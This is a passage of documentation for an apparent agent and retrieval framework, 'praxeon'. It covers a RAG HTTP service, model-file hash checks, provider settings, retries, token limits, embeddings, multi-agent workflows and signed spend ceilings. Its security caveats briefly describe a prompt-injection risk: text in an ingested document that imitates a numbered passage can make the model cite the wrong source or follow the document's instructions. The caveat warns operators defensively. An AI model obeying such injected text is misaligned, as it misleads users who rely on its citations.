| `POST /ingest?document=ID` | Takes the body's bytes as one document. Tika reads it, and it is cut into chunks by its headings, embedded and indexed. `&name=` gives Tika the file's name, and `&locale=` the document's language (`en` by default). Sending the same id again replaces the document. |
| `POST /ask` | Takes `{"question": "...", "locale": "en"}`; `locale` is optional. |
| `POST /retrieve` | A search without an answer: the chunks found, each with its score from every stage. The request and the reply are those of "Search over HTTP" in section 12, and the corpus is `documents`. |
| `GET /healthz` | 200 when the process answers. |
| `GET /readyz` | 200 when the database answers too; 503 when it does not, or when the service is stopping. |

```sh
curl -H 'Content-Type: application/pdf' --data-binary @handbook.pdf \
  'http://127.0.0.1:8080/ingest?document=handbook'
# {"document":"handbook","result":"added","embedded":2}

curl -d '{"question": "When is my payout sent?"}' http://127.0.0.1:8080/ask
# {"answer":"It is sent on the first business day [1].","truncated":false,"searched_everything":true,
#  "chunks":[{"id":"e23a95...","document":"handbook","locator":"Payouts","text":"...","cited":true}, ...]}
```

- `result` is `added`, `replaced` or `unchanged`. `embedded` is how many of the document's chunks were
  embedded. If the embedding server fails on the document, it is stored and the reply is 502
  `embedding_failed` with its id in `document`; sending it again embeds what is missing. Other
  documents are not affected.
- After the embedding model changes, each document is embedded again when it is next sent. Until then
  `searched_everything` is false.
- `chunks` lists every passage the model was given, and `cited` marks those the answer names. When
  nothing is found the model is not asked, `answer` is null and `chunks` is empty.
- `truncated` is true when the answer reached `PRAXEON_SERVICE_ANSWER_TOKENS`. `searched_everything`
  is false while some chunk is not indexed yet.
- When the model gives no text, the reply is 502 `answer_empty`. A model that reasons before it
  answers can use every token it is allowed on the reasoning. Raise `PRAXEON_SERVICE_ANSWER_TOKENS`, and
  give llama-server a context (`-c`) that holds the passages and that many tokens. Test before you
  limit the reasoning instead: with granite-4.2-3b, both `PRAXEON_LLAMA_CPP_REASONING_EFFORT=none`
  and llama-server's `--reasoning-budget 512` made it write its reasoning into some answers, which
  then cited passages they did not use.
- An error is `{"error": "a_code", "message": "..."}`. When every work slot is in use the reply is
  503 `busy`. A query parameter with a control character in it is 400 `parameter_malformed`. A
  document whose text is more than 16 MiB once Tika has read it is 422 `document_unreadable`.

**There is one shared set of documents.** Any caller who can reach the service can read and cite text
from every document in it, and can replace any document by sending another under the same id. It keeps
no record of who sent what. Do not put documents in it that some of its callers may not see.

**A document can mislead the citations.** The passages are given to the model as numbered text. A
document can hold text that looks like another numbered passage, and the model may then cite the wrong
number, or follow an instruction in the document although it is told not to. Take documents only from
sources the deployment trusts, and read the cited passage's `text` before relying on an answer.

**The service does not authenticate its callers.** It listens on loopback until told otherwise, and
an authenticating proxy belongs in front of it. It answers only requests addressed to one of its
names, and refuses any request a web page sends (one with an `Origin` or `Sec-Fetch-Site` header), so
a page open on a machine that can reach it cannot use it. The two health paths answer anyone.

| Setting | Default | |
|---|---|---|
| `DATABASE_URL` | required | A Postgres URL. The database needs the `vector` extension. The tables are made when absent. This host is not checked against `PRAXEON_OFFLINE_HOSTS`. |
| `PRAXEON_MODEL_MANIFEST` | required | See "Model files checked at startup" below. |
| `PRAXEON_LLM_*`, `PRAXEON_EMBED_*` | required | The chat and embedding providers. |
| `PRAXEON_RERANK_*` | none | A reranker, used when set. |
| `PRAXEON_TIKA_BASE_URL` | required | |
| `PRAXEON_TOKENIZER_BASE_URL` | the embedding server's | The llama-server whose tokenizer measures chunks. |
| `PRAXEON_CHUNK_TOKENS` | 512 | The largest chunk. |
| `PRAXEON_SERVICE_HOST`, `PRAXEON_SERVICE_PORT` | 127.0.0.1, 8080 | |
| `PRAXEON_SERVICE_NAMES` | none | The host names callers use, separated by commas, without ports. Required when `PRAXEON_SERVICE_HOST` is `0.0.0.0` or `::`. |
| `PRAXEON_SERVICE_CONCURRENCY` | 4 | Questions and searches worked on at once. Each has its own database connection. One more gets a 503. |
| `PRAXEON_SERVICE_INGEST_CONCURRENCY` | 2 | Documents taken in at once, beside the questions. Each has its own database connection. One more gets a 503, and so does one that waits 30 seconds for another to be stored. |
| `PRAXEON_SERVICE_PASSAGES` | 8 | Passages the model is given. |
| `PRAXEON_SERVICE_RERANK_CANDIDATES` | 150 | Passages the reranker orders for each question or search; never fewer than `PRAXEON_SERVICE_PASSAGES`, or than a search's `k`. See below. |
| `PRAXEON_SERVICE_ANSWER_TOKENS` | 4096 | The most tokens the model may write for one answer, its reasoning included. |
| `PRAXEON_SERVICE_TIMEOUT_SECONDS` | 600 | For each request to a model server. |
| `PRAXEON_SERVICE_MAX_DOCUMENT_BYTES` | 52428800 | All the request bodies the service holds at once take at most an eighth of its heap, or twice this if that is more. A request past that gets a 503. |
| `PRAXEON_SERVICE_DRAIN_TIMEOUT_SECONDS` | 20 | How long SIGTERM waits for requests in progress, after 5 seconds in which it still accepts. |

**On a CPU the reranker takes most of the time an answer takes.** The time grows with the number of
passages it orders. With granite-embedding-reranker-english-r2 in Text Embeddings Inference 1.10.1 on
one laptop CPU, passages of up to 120 tokens took about a quarter of a second each: some 26 seconds
for the default 150, against 3 to 9 seconds for the chat model on a GPU. Lower
`PRAXEON_SERVICE_RERANK_CANDIDATES`, or run the reranker on a GPU. That server also took nearly two
minutes to start answering there. Give the reranker's files a directory of their own: the service
refuses to start when the model directory holds a file its manifest does not list.

A setting that is missing or wrong stops the program before it listens, with an exit code the image's
README lists.

### Model files checked at startup (`praxeon/models`)

A deployment that runs its own models lists every model file in a manifest, and the service
refuses to start when a file differs from what was reviewed (#1458). The reason: llama.cpp's GGUF
parser has had repeated memory-safety advisories, so a model file is trusted input, and only a
reviewed one may be loaded.

The manifest is one s-expression. It holds plain data only, and `;` comments are allowed:

```lisp
(:model-manifest
 (:model :role :embed
         :model-id "granite-embedding-english-r2"   ; the id the inference server serves it under
         :path "granite-embedding-english-r2.Q8_0.gguf"
         :size 291123456
         :sha256 "<64 lowercase hex digits>"
         :source "https://huggingface.co/<org>/<repo>"
         :revision "<the commit the file came from>"
         :licence "Apache-2.0"
         :origin "<developer, country>"
         :origin-record "<path to the reviewed origin record>"
         :width 768)                                ; an :embed model only
 (:model :role :chat ...))
```

- `:role` is `:chat`, `:embed` or `:rerank`. Every field is required, except `:width`, which an
  `:embed` model must have and no other may.
- `:path` is relative to the model directory and cannot leave it.
- `:origin-record` points to the model's reviewed origin record, which the licence check in
  `praxeon/docs/licence-policy.md` reads.

Set `PRAXEON_MODEL_MANIFEST` to the manifest's path, and `PRAXEON_MODEL_DIR` to the model
directory if the manifest is not in it. At startup, call
`(praxeon/models:verify-model-manifest-from-env)`. It returns NIL when no manifest is set.
Otherwise it checks the following, in this order, and the service should not start if it signals:

1. Every file under the model directory, at any depth, is listed, except the manifest itself.
   Another file signals `praxeon/models:unlisted-model-file`.
2. Every listed file exists and has the listed size. Otherwise it signals
   `praxeon/models:model-file-mismatch`, with field `:missing` or `:size`.
3. Every listed file's SHA-256 is the listed one. Otherwise `model-file-mismatch` with `:sha256`.
   The digest is computed by the system's OpenSSL 3 through `aion/evp`, so on a host in FIPS mode
   the FIPS provider computes it. Without libcrypto, it signals `aion/evp:evp-unavailable`; there is
   no fallback to another hash.

A malformed manifest signals `praxeon/models:model-manifest-invalid`, naming the entry and the
field.

After the check, `praxeon/retrieval:deriver-of` adds the embedding file's SHA-256 to the deriver
recorded with each embedding, as in `granite-embedding-english-r2/768/sha256:<digest>`. So when the
file behind a model id changes, existing embeddings are stale and `embed-pending` makes them
again. Expect that once, the first time a corpus is embedded after a manifest is introduced.

To compute a file's entry: `sha256sum <file>` and `stat -c %s <file>`, or
`(aion/evp:file-sha256 #p"<file>")`, which returns the digest and the byte count.

### Per-agent models (roles)

Model config is **not global** — each agent resolves its own provider by **role**.
Resolution is most-specific-first: `PRAXEON_<ROLE>_<VAR>` > `PRAXEON_<IMPL>_<VAR>` >
the shared `PRAXEON_LLM_<VAR>` (for `MODEL`, `IMPL`, `API_KEY`, `AUTH`, `BASE_URL`).
The shared level applies only when the role's provider is the one `PRAXEON_LLM_IMPL`
names. A role that selects a different provider (`PRAXEON_<ROLE>_IMPL`) gets its
settings from `PRAXEON_<ROLE>_<VAR>` or `PRAXEON_<IMPL>_<VAR>`. When that provider is
a hosted one (`anthropic`, `openrouter`, `meta`) and neither key variable is set, building it
signals `praxeon/conditions:missing-provider-key`, which names both variables.
So one process runs several agents, each on its own model/vendor:

```sh
PRAXEON_LLM_MODEL=claude-sonnet-5-5                # shared default (any role)
PRAXEON_ELISE_MODEL=claude-opus-5-5                # Elise deliberates (therapist)
PRAXEON_TRANSLATE_MODEL=claude-haiku-4-5-20251001  # the translator agent
# PRAXEON_SCRIBE_MODEL=...                          # a future agent: just add a var
```

In code, an agent asks for its role's provider — NIL role = the old global default:

```lisp
(praxeon/llm:make-provider-from-env :role :elise)      ; PRAXEON_ELISE_* -> PRAXEON_<IMPL>_* -> PRAXEON_LLM_*
(praxeon/translate:make-translator)                    ; role :translate, by default
(praxeon/llm:model-of (praxeon/llm:make-provider-from-env :role :scribe))  ; check it
```

In a **fresh** REPL this is automatic. To pick up an edited `.env` in a
**running** REPL, force a reload (env vars already set are not overwritten by
default), then rebuild the agent:

```lisp
(praxeon/config:load-dotenv :override t)
(defparameter *e* (praxeon/elise:make-elise))
```

### Retrying a provider that is busy (`praxeon/llm:*retry*`)

A model, embedding or rerank service sometimes answers 429 (too many requests), 503 or, for
Anthropic, 529 (overloaded). By default praxeon sends each request once and signals
`praxeon/conditions:provider-request-failed`, which now carries the service's `Retry-After` in
seconds (`provider-request-failed-retry-after`). To have such requests tried again, set
`praxeon/llm:*retry*` to an `aion/retry` policy (#79):

```lisp
(setf praxeon/llm:*retry* (aion/retry:make-retry-policy :name "llm" :max-attempts 4))
```

Then `complete`, `embed`, `embed-batch`, `embed-documents`, `embed-query` and `rerank` retry a
failure the policy finds retryable. With the default `:retryable`, that is a 408, 425, 429, 503
or 529, or a connection that failed before the request was sent. Each retry waits at least the
service's `Retry-After`. A `Retry-After` longer than the policy's `:max-delay` stops the retrying
instead of waiting that long. Each retry is logged at info.

- The wait sleeps the calling thread, so do not set it for code that runs on a libuv loop
  thread; `aion/retry` refuses to start there.
- A call made inside another retried call is not retried again, so the attempts do not multiply.
- A streamed completion is retried only while none of its text has reached `*on-text*`, because
  a second attempt would send the same text again.
- It is a variable rather than a key on `complete`, because a key on `complete` would oblige every
  provider's method to accept it, providers outside this tree included. Bind it around a call to
  retry only that call.

### Vendor-specific request fields (`:extra-body`, `praxeon/llm:*extra-body*`)

Some request settings exist for one vendor only. Two that apps ask for are OpenAI's
`"store": false`, which asks OpenAI not to store the request, and OpenRouter's
`"provider": {"data_collection": "deny"}`, which routes the request only to upstream providers
that do not collect data (OpenRouter also has `"zdr": true` in the same object, for endpoints
with zero data retention). praxeon adds such fields to the JSON body it sends (#1172).

The fields are a JSON object, given as a string of JSON or as an `equal` hash-table with string
keys. There are three places to set them:

```lisp
;; 1. On the provider, for every request it sends.
(make-instance 'praxeon/llm:openai-compatible :impl "openrouter" :model "openai/gpt-4o-mini"
               :extra-body "{\"provider\": {\"data_collection\": \"deny\"}}")

;; 2. Around the calls that need them. A field here replaces the provider's field of the same name.
(let ((praxeon/llm:*extra-body* "{\"store\": false}"))
  (praxeon/llm:complete provider messages))
```

```sh
# 3. In the environment, for a provider made by make-provider-from-env. Read like the other
#    settings: PRAXEON_<ROLE>_EXTRA_BODY, then PRAXEON_<IMPL>_EXTRA_BODY, then
#    PRAXEON_LLM_EXTRA_BODY when <IMPL> is the backend PRAXEON_LLM_IMPL names.
PRAXEON_OPENROUTER_EXTRA_BODY='{"provider": {"data_collection": "deny"}}'
PRAXEON_OPENAI_EXTRA_BODY='{"store": false}'
```

- A field the provider builds itself (`model`, `messages`, `max_tokens`, `temperature`, `tools`,
  `tool_choice`, `stream`, and for Anthropic `system`, for OpenAI-compatible backends
  `response_format` and `stream_options`) is refused with
  `praxeon/conditions:invalid-extra-body`. Set those through `complete`'s arguments.
- Fields that are not a JSON object with string keys signal the same condition, when the provider
  is made for `:extra-body` and the environment, and at the request for `*extra-body*`. The
  message names the problem and never quotes the value.
- The Anthropic and OpenAI-compatible providers add the fields
  (`praxeon/llm:supports-extra-body-p` is true for both). A provider class that does not say it
  can makes `complete` signal `praxeon/conditions:extra-body-unsupported` when `*extra-body*` has
  fields, before anything is sent, instead of sending the request without them.
- A thread started through `aion/dynamic:inheriting`, as an agent's parallel children are,
  carries `*extra-body*`.
- praxeon logs only whether `*extra-body*` was set, never the fields.
- praxeon does not check the fields against what the vendor accepts. A field the vendor does not
  know may be ignored or refused by the vendor; read its documentation. When OpenRouter finds no
  upstream provider that meets a routing restriction, the request fails as any refused request
  does, with `praxeon/conditions:provider-request-failed`, whose status, error code and body say
  why. praxeon has no separate condition for that case.

### A provider on this machine: no redirects and no proxy

Write an IPv6 address in a base URL in brackets, `http://[::1]:11434/v1`, and an international host
by its `xn--` name. A provider made with a URL whose host cannot be told signals an error, whether or
not `PRAXEON_OFFLINE` is on. `praxeon/llm:check-provider-url` makes that check for an app's own URL.

A provider whose endpoint is loopback (`localhost`, `127.0.0.0/8`, `::1`, decided from the URL's
text by `praxeon/llm:endpoint-loopback-p`, with no DNS lookup) sends every request so that it
stays on this machine (#1341):

- **It follows no redirect.** A `3xx` from the local server is the response, and the call
  signals `praxeon/conditions:provider-request-failed`. A server on a local port therefore cannot
  send the request, with the text or prompt in its body, to another host or to another port.
- **It uses no proxy,** for `https` as well as `http`, so `HTTPS_PROXY` cannot carry a request to
  `https://localhost:8080/v1` off the machine.

This applies to chat, embedding and image providers, with or without `:stay-local`. The rule is
`praxeon/llm:local-request-arguments`. `:stay-local t` still matters for an endpoint that is not
loopback: a provider made with it refuses to send there at all, with
`aion/http-client:stay-local-refused`.

An endpoint on another machine in your network, such as `http://192.168.1.5:8080/v1`, is not
loopback, so its requests use a configured proxy and follow redirects as before.

### When a provider refuses a request (`provider-request-failed-body`)

A request the service refuses, such as a 400, signals `praxeon/conditions:provider-request-failed`.
Its report, which praxeon also logs, gives the HTTP status, the service's error type and code, and
the length of the response body, for example `HTTP 400, INVALID_ARGUMENT, code 400, a response
body of 132 characters`. It never includes the body or the service's message, because either can
quote the request, and the request can hold the conversation (#719). The service's explanation is
on the condition, as `provider-request-failed-body`:

```lisp
(handler-case (praxeon/llm:complete provider messages)
  (praxeon/conditions:provider-request-failed (c)
    (format *error-output* "~&The provider refused the request: ~A~%"
            (praxeon/conditions:provider-request-failed-body c))))
```

The body is the response text as the service sent it, or NIL when no response came, as when the
connection failed. Show it to a developer; do not write it to a log. The error type and code are
also on the condition, as `provider-request-failed-error-type` and
`provider-request-failed-error-code`. They are read from Anthropic's and OpenAI's error objects,
and from the array that Google's OpenAI-compatible endpoint sends, where the type is Google's
`status`, such as `INVALID_ARGUMENT`.

### Tool calls that carry `extra_content` (Gemini)

Google's OpenAI-compatible endpoint (`:impl "openai"` with
`https://generativelanguage.googleapis.com/v1beta/openai` as the base URL) puts the model's thought
signature in each tool call's `extra_content`. It answers 400 to the next request when a tool call
comes back without it. praxeon keeps a tool call's `extra_content` as the server sent it, as
`praxeon/llm:tool-call-extra-content` on the call and `:extra-content` on the history's tool-use
part, and sends it back unchanged with that call on every later request (#1368). An app that
stores an agent's history and reads it back has to keep the `:extra-content` key on those parts.

### OpenAI's reasoning effort (`:reasoning-effort`)

`openai-compatible` sends `reasoning_effort` when it is given one, and only then (#1373):

```lisp
(make-instance 'praxeon/llm:openai-compatible :impl "openai" :model "gpt-5.6-sol"
                                              :base-url "https://api.openai.com/v1"
                                              :reasoning-effort "none")
```

or, for a provider made from the environment, `PRAXEON_OPENAI_REASONING_EFFORT=none`, read like
the other settings (`PRAXEON_<ROLE>_REASONING_EFFORT`, then `PRAXEON_<IMPL>_REASONING_EFFORT`,
then `PRAXEON_LLM_REASONING_EFFORT` for the shared backend).

- The value is a string, sent as it is. praxeon does not check it against a list, because the
  values a model accepts differ per model; the service's 400 says which it takes. A value that is
  not a string signals `praxeon/conditions:invalid-provider-setting` when the provider is made.
- Without it, the request is the one sent before.
- `reasoning_effort` is a field praxeon builds, so `:extra-body` cannot set it.
- On OpenAI's Chat Completions, some reasoning models refuse function tools unless
  `reasoning_effort` is `"none"`, and the GPT-6 models refuse `"none"` as well. This is a
  consuming app's measurement of 2026-11-28, not praxeon's. Those models need OpenAI's Responses
  API for tools, which is the second half of #1373.
### OpenAI's Responses API (`openai-responses`)

`praxeon/llm:openai-responses` speaks OpenAI's Responses API (#1373). It takes the same settings
as `openai-compatible` (`:model`, `:api-key`, `:base-url`, `:extra-body`, `:reasoning-effort`,
`:stay-local`), read under `PRAXEON_OPENAI_RESPONSES_*`.

- **The history stays in praxeon.** Every request sends `store: false` and the whole conversation,
  and never `previous_response_id`, which would keep the conversation on OpenAI's servers.
  `:extra-body` cannot set `store`, `include`, `reasoning` or `previous_response_id`.
- **Reasoning items go back.** A reasoning model returns reasoning items with their
  `encrypted_content`, and they have to be sent back in their places on the requests that follow
  within a tool loop. praxeon keeps them with the tool call they came before, as
  `praxeon/llm:tool-call-provider-items` and `:provider-items` on the history's tool-use part,
  together with the `function_call` item itself, and sends them back unchanged. An app that stores
  an agent's history and reads it back has to keep `:provider-items`. A reasoning item before a
  final text answer is not sent back.
- **`:reasoning-effort`** is sent as `reasoning: {"effort": ...}`, only when set.
- **Tools and tool choice** work as on the chat path, as do streaming and the usage counts. A
  refused request signals `provider-request-failed` with the body on the condition. A stream that
  ends without its `response.completed` event signals too.
- **Structured output:** `generate-structured` forces a tool call, as on `openai-compatible`,
  and `complete-with-schema` sends the schema as `text.format`. Nobody has checked whether the
  GPT-6 models accept a forced function on the Responses API. If they refuse it, the failure is an
  HTTP 400 on the first structured call.

The wire format comes from OpenAI's API reference and guides, read on 2026-11-28. No request was
sent to OpenAI to check it. Two things are assumed, because the documentation read did not show
them: whether a stream sends `event:` lines and ends with `data: [DONE]` (both forms are read),
and the exact body of a 400.

### The output limit (`:max-tokens`)

Each model call of a turn may generate at most a set number of output tokens. The text, the
arguments of a tool call and a thinking model's thinking all count. The limit is `:max-tokens`
on `run-turn` (or `run-turn-through`), else the agent's `max-tokens` slot, else
`praxeon/llm:*default-max-tokens*`, which is 8,192. It is a ceiling, not a charge: a provider
bills the tokens the model generates.

```lisp
(praxeon/actor:make-agent :provider p :max-tokens 16000)   ; every turn of this agent
(praxeon/actor:run-turn agent "Summarise the report." :max-tokens 32000)  ; this turn only
```

A step that reaches the limit before the model has finished is not used (#326). Its tool calls
are not run and its text is not returned as the answer. `run-turn` emits a `:truncated` event and
signals `praxeon/conditions:output-truncated`, which names the step and the limit. It is a
`deliberation-failure`, so with no handler the turn ends there with an error. A handler picks one
of three restarts:

- `retry-with-max-tokens` asks the model again with a larger limit, for the rest of the turn. The
  retry counts against `:max-steps`.
- `accept-truncated` ends the turn with the cut-off text. `run-turn` returns it with a second
  value, `:truncated`.
- `abandon-turn` ends the turn with no answer. `run-turn` returns NIL and `:abandoned`.

This handler retries once at 32,000 tokens and, if the step is cut off again, accepts the text
and says it is incomplete:

```lisp
(multiple-value-bind (text mark)
    (handler-bind ((praxeon/conditions:output-truncated
                     (lambda (c)
                       (if (< (praxeon/conditions:output-truncated-max-tokens c) 32000)
                           (praxeon/conditions:retry-with-max-tokens 32000 c)
                           (praxeon/conditions:accept-truncated c)))))
      (praxeon/actor:run-turn agent "Write the full plan on the whiteboard."))
  (if (eq mark :truncated)
      (format nil "~A~%~%(The answer was too long and was cut off.)" text)
      text))
```

**When a turn runs out of steps.** `:max-steps`, 8 by default, bounds how many times a turn asks
the model. A turn that uses every step without an answer signals `deliberation-failure` ("no final
answer within N steps"), and what it read is not turned into an answer. Pass
`:on-step-limit :wrap-up` to `run-turn`, `run-turn-through` or `continue-turn` to make the last
step a wrap-up instead (#1182). That step offers the model no tools and asks for the best answer
from what the turn gathered. `run-turn` returns the answer with a second value, `:wrapped-up`, so
the app can tell it from an ordinary answer, for example to say it may be incomplete. The
wrap-up is one of the `:max-steps`, so the limit stays the ceiling, and it emits a `:usage` event
like any step. A turn that answers before its last step is not affected.

- `:wrap-up` needs `:max-steps` of at least 2, one to gather and one to answer. Any other value,
  or `:wrap-up` with fewer steps, signals an error before anything is recorded.
- The instruction goes in the system prompt for that one call only, after any cached prefix. The
  history gains the answer and nothing else.
- A model that asks for tools in the wrap-up anyway is not obeyed: the calls are not run or
  recorded, and the turn signals `deliberation-failure` as it would without the option.

```lisp
(multiple-value-bind (text mark)
    (praxeon/actor:run-turn agent "Compare the three reports." :max-steps 6 :on-step-limit :wrap-up)
  (if (eq mark :wrapped-up)
      (format nil "~A~%~%(I ran out of steps; this is what I found so far.)" text)
      text))
```

**When the model calls a tool the agent does not have.** Models invent tool names, or call one
from another agent's set. Such a call is answered as not run, and the turn goes on (#1196): the
model is told `Not run: there is no tool named "x". The tools available are: ...`, and can try
again within the turn's `:max-steps`. The same answer is given for a means the turn's `:permit`
does not allow, and the list holds only the tools the turn offered the model, so the answer cannot
be used to find out what else is registered. At most `praxeon/actor:*max-unknown-tool-calls*`
such calls, 3, are answered in one turn; the next signals `means-failure` and the turn fails, as
every such call did before.

### Embeddings

An embedding provider turns text into a vector (`praxeon/llm:embed`,
`praxeon/llm:embed-batch`). It is configured with its own variables and never reads the
chat ones: not `PRAXEON_<ROLE>_<VAR>`, and not `PRAXEON_LLM_<VAR>`.

**There is no default embedding provider.** `make-embedding-provider-from-env` returns a
provider only when `PRAXEON_<ROLE>_EMBED_IMPL` or `PRAXEON_EMBED_IMPL` names one.
Otherwise it signals `praxeon/conditions:no-embedding-provider` before any request is made,
and an app that can work without embeddings handles that condition and uses exact search.
Impls: `openai`, `ollama`, `llama-cpp`, `openrouter`, `voyage`.

Retrieval code embeds stored text with `embed-documents` and a search with `embed-query`.
A service that treats the two differently (Voyage) is told which one it is getting; for the
others the two calls send the same request. Both split their texts into as many requests as
the service's limits require, and keep the results in input order.

For embedding backend `X`, each setting resolves most-specific-first:

1. `PRAXEON_<ROLE>_EMBED_<SETTING>`, when a role is being resolved;
2. `PRAXEON_EMBED_<SETTING>`;
3. `X`'s own variable: `PRAXEON_<X>_API_KEY` and `PRAXEON_<X>_BASE_URL` for the key and
   the endpoint; `PRAXEON_<X>_EMBED_MODEL` and `PRAXEON_<X>_EMBED_DIMENSIONS` for the model
   and the width, because `PRAXEON_<X>_MODEL` is the chat model of a backend that serves both;
4. `X`'s built-in default, where it has one. No backend has a default key. `openai` has no
   default endpoint or model, and `ollama`, `llama-cpp` and `openrouter` no default model
   (#1455): a missing one signals `praxeon/conditions:missing-provider-setting`, which lists
   the variables above. While `PRAXEON_OFFLINE` is on, no default model is used at all.

| Setting | Role level | Process level | Backend's own | Default (`openai`) |
|---|---|---|---|---|
| backend | `PRAXEON_<ROLE>_EMBED_IMPL` | `PRAXEON_EMBED_IMPL` | — | none |
| key | `PRAXEON_<ROLE>_EMBED_API_KEY` | `PRAXEON_EMBED_API_KEY` | `PRAXEON_<X>_API_KEY` | none |
| endpoint | `PRAXEON_<ROLE>_EMBED_BASE_URL` | `PRAXEON_EMBED_BASE_URL` | `PRAXEON_<X>_BASE_URL` | none (before #1455, `http://localhost:11434/v1`) |
| model | `PRAXEON_<ROLE>_EMBED_MODEL` | `PRAXEON_EMBED_MODEL` | `PRAXEON_<X>_EMBED_MODEL` | none (before #1455, `text-embedding-3-small`) |
| width | `PRAXEON_<ROLE>_EMBED_DIMENSIONS` | `PRAXEON_EMBED_DIMENSIONS` | `PRAXEON_<X>_EMBED_DIMENSIONS` | `1536` |

`openrouter` defaults its endpoint to `https://openrouter.ai/api/v1` and, being hosted,
signals `missing-provider-key` when no key variable is set. `ollama` defaults its endpoint to
`http://localhost:11434/v1` and `llama-cpp` to `http://127.0.0.1:8080/v1`. In a variable name,
a hyphen in the backend's name is an underscore: `PRAXEON_LLAMA_CPP_EMBED_MODEL`.

`voyage` (Voyage AI, #286) defaults to `https://api.voyageai.com/v1`, model `voyage-4` and
width `1024`, and requires a key, so an app sets only the impl and the key:

```sh
PRAXEON_EMBED_IMPL=voyage
PRAXEON_VOYAGE_API_KEY=pa-...
# PRAXEON_VOYAGE_EMBED_MODEL=voyage-4-large     # or voyage-4-lite
# PRAXEON_VOYAGE_EMBED_DIMENSIONS=512           # 256, 512 or 1024; 2048 cannot be indexed by pgvector
```

Every Voyage request sends `truncation: false`, so a text longer than the model accepts is an
error rather than a vector for its beginning.

```lisp
(handler-case (praxeon/llm:make-embedding-provider-from-env)
  (praxeon/conditions:no-embedding-provider () nil))   ; NIL -> use exact search
```

## 9. Coordinate multiple agents (delegation + workflow)

Praxeon runs several agents together two complementary ways — and each agent keeps
its own provider, so its own model/vendor (see §8, roles). `actor` =
`praxeon/actor`, `wf` = `praxeon/workflow`; both are network-free tested.

**Delegation (model-driven)** — register one agent as another's *means*. The
coordinator's model decides to call it; the sub-agent runs its *own* turn and its
answer returns as the tool result:

```lisp
(actor:register-agent-as-means coordinator translator)  ; sub advertised by its name
;; now the coordinator's model can delegate a subtask to `translator`, which
;; deliberates on its own provider and hands back its answer.
```

**Workflow (code-driven)** — sequence agents through ordered steps (and `parallel`
fan-out groups) toward a shared goal, threading each output through a shared
blackboard:

```lisp
(defvar *flow*
  (wf:make-workflow :report "Produce a report"
    (wf:step :research researcher "find sources on X")
    (wf:parallel                                   ; fan-out: independent, isolated
      (wf:step :pro pro "argue for")
      (wf:step :con con "argue against"))
    (wf:step :write writer                         ; a prompt fn reads the blackboard
      (lambda (bb) (format nil "Write using: ~A / ~A"
                           (wf:bb-result bb :pro) (wf:bb-result bb :con))))))

(let ((bb (wf:run-workflow *flow*)))
  (wf:bb-final bb))                                ; the last step's answer
```

Delegation is the model's choice; a workflow is your deterministic plan. See
[`docs/wiki/Framework-Praxeon.md`](../../docs/wiki/Framework-Praxeon.md) (multi-agent
coordination). (This is the substrate for Elise's future "Scribe" and for
ChatRBT — a background agent producing structured artifacts alongside the chat.)

## 10. Put a spend ceiling on an agent (`praxeon/ceiling`)

An agent endpoint anyone can reach is billed to one API key. Before exposing one, give it a
ceiling — and give it the kind that **refuses before spending**, not the kind that discovers
the limit afterwards.

### Two ceilings, and only one of them is the framework's

- **The runaway cap** — *one person with `curl` and a loop*. Per session, bounded by tokens
  and by calls. **This is praxeon's job**, and it is what this module does.
- **The monthly tier quota** — *what this membership tier includes*. **This is your
  application's job**, enforced when it mints a grant, because your application is what holds
  the ledger and the pricing model.

Splitting them is what lets the agent hold no database credential.

### The grant

Your application signs a grant with an **Ed25519 private key**. Praxeon verifies it with the
**public** key, so this side can check a grant and cannot issue one — compromising the agent
host does not yield unlimited-budget grants.

```json
{ "principal": "user-42", "group": "acme",
  "capabilities": ["search"],
  "token_cap": 50000, "call_cap": 20,
  "expires_at": 3960000000, "audience": "my-agent" }
```

```lisp
(defvar *verifier* (ceiling:make-ed25519-verifier *app-public-key* :audience "my-agent"))

(let* ((grant  (ceiling:verify-grant *verifier* payload signature))
       (ledger (ceiling:make-ledger grant)))
  ...)
```

`verify-grant` signals `grant-invalid` — with a reason — on a bad signature, an expired
grant, or one minted for a different audience. The signature is checked **before** anything
in the payload is believed, including its expiry.

### Enforcement is a stage, so a refusal costs nothing

```lisp
(turn:run-chain (list (ceiling:budget-guard ledger :estimate 1200)
                      (ceiling:capability-guard ledger "search")
                      (ceiling:meter ledger :model "claude-x"
                                            :input-fn       (lambda () (llm:completion-input-tokens c))
                                            :output-fn      (lambda () (llm:completion-output-tokens c))
                                            :cache-read-fn  (lambda () (llm:completion-cache-read-tokens c))
                                            :cache-write-fn (lambda () (llm:completion-cache-write-tokens c))))
                effect
                (turn:make-turn user-input "en"))
```

The guards are **enter** stages, so a refusal comes before the model call. `budget-guard` signals
`ceiling:budget-exhausted`, an error, and your handler chooses a restart with a function of
`praxeon/conditions`: `refuse-turn` halts the turn with the reason in its note, and `continue-over-budget`
runs it anyway. With no handler the error leaves the chain. `capability-guard` halts the turn.
The meter is a **leave** stage, so a refused turn is not billed for the budget it was
refused by.

These stages see a turn as one step: the budget is checked before its first model call only, and a turn
that fails is not charged. An agent can carry its budget itself, which checks and charges every model call:

```lisp
(actor:make-agent
 :provider provider
 :before-model-call (lambda (estimate) (ceiling:check-budget ledger estimate))
 :after-model-call  (lambda (usage)
                      (ceiling:record-usage ledger :input (getf usage :input) :output (getf usage :output)
                                                   :cache-read (getf usage :cache-read)
                                                   :cache-write (getf usage :cache-write)
                                                   :estimated-input (getf usage :estimated-input)
                                                   :estimated-output (getf usage :estimated-output))))
```

`praxeon/persona:persona-agent` (section 17) sets both. The restarts are then `continue-over-budget` and
`abandon-turn`. The last call before the cap can go past it, because its output is known only afterwards.

**Wire all four counts** (pre-publication issue 417). A provider reports base input, output, tokens *read* from a
cached prefix and tokens *written* to one, and `input_tokens` is the input that was **not**
served from cache. A meter given only the first two charges nothing for a cached prefix —
measured before the fix, a turn reporting `input 10 / output 40 / cache-read 5000` charged
**50**, and ten such turns against a 1000-token cap left the guard still permitting more
after the session had reported 50500. Omitting the two cache readers still compiles and still
runs; it just under-counts, in the direction that reads as headroom.

All four counts are recorded **separately** in the usage line, with `:charged` beside them:
`NIL` means the provider reported nothing and `0` means it reported a miss, and a line that
folded a cache read into `input` could bound a runaway but could not explain a bill.

What the guard *charges* is `ceiling:chargeable-tokens` under `ceiling:*token-weights*`,
which is **parity by default** — one chargeable token per reported token, whatever kind. The
cap is denominated in tokens, not money, and a guard should over-count a cheap token rather
than under-count it. A host that wants cost-shaped accounting binds `*token-weights*`; its
docstring carries the provider's price ratios with the date they were read, because those are
a vendor fact that changes.

One consequence for `budget-guard`: since the cached prefix is now charged, **the estimate has
to include it**. The `1200` above was written when a cache read cost the ledger nothing; a
